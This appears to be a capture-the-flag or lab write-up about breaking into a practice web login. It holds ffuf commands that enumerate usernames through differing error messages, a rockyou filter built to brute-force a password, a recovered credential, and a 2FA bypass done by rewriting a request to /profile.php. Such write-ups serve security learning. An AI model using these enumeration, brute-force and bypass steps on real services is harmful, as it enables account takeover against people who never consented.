```
Password does not meet our password policy:

- Contains at least one digit
- Contains at least one lower-case character
- Contains at least one upper-case character
- Contains NO special characters
- Is exactly 12 characters long
```
I got this while creating my account. 


![[Pasted image 20261214073657.png]]
So I know there are two parameters
username:password

When I logged in I could not find anything interesting.
Further research I found out that when we put right username and wrong password it gives error "Invalid Credentials" But If both are wrong it gives "Unknown username or password."
So maybe we can try fuzzing for the usernames. 

```
ffuf -w /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt:USER \
-u http://154.57.164.79:32794/login.php \
-X POST \
-H "Content-Type: application/x-www-form-urlencoded" \
-b "PHPSESSID=iotrh9q33kfjmsi515ffu7r9ds" \
-d "username=USER&password=test" \
-fr "Unknown username or password"
```

![[Pasted image 20261214074745.png]]
So I know that username "gladys" exists.

Now I can try to brute force the password aswell based on the conditions we were provided above.

```
grep -E '^[a-zA-Z0-9]{12}$' /usr/share/wordlists/rockyou.txt \
| grep -E '[0-9]' \
| grep -E '[a-z]' \
| grep -E '[A-Z]' \
> custom-rockyou.txt
```

```
ffuf -w brute.txt \
-u http://154.57.164.79:32794/login.php \
-X POST \
-H "Content-Type: application/x-www-form-urlencoded" \
-b "PHPSESSID=iotrh9q33kfjmsi515ffu7r9ds" \
-d "username=gladys&password=FUZZ" \
-fr "Invalid credentials"
```

![[Pasted image 20261214075414.png]]
Interesting.

I was able to login thru gladys:dWinaldasD13
It asked me for the OTP and I tried everything but nothing worked. 
Then I remembered about my personal user that I created it showed me that the profile.php is a page that exists. So I sent the otp request to repeater there I changed POST -> GET and /2fa.php -> /profile.php and I got my flag.
![[Pasted image 20261214081640.png]]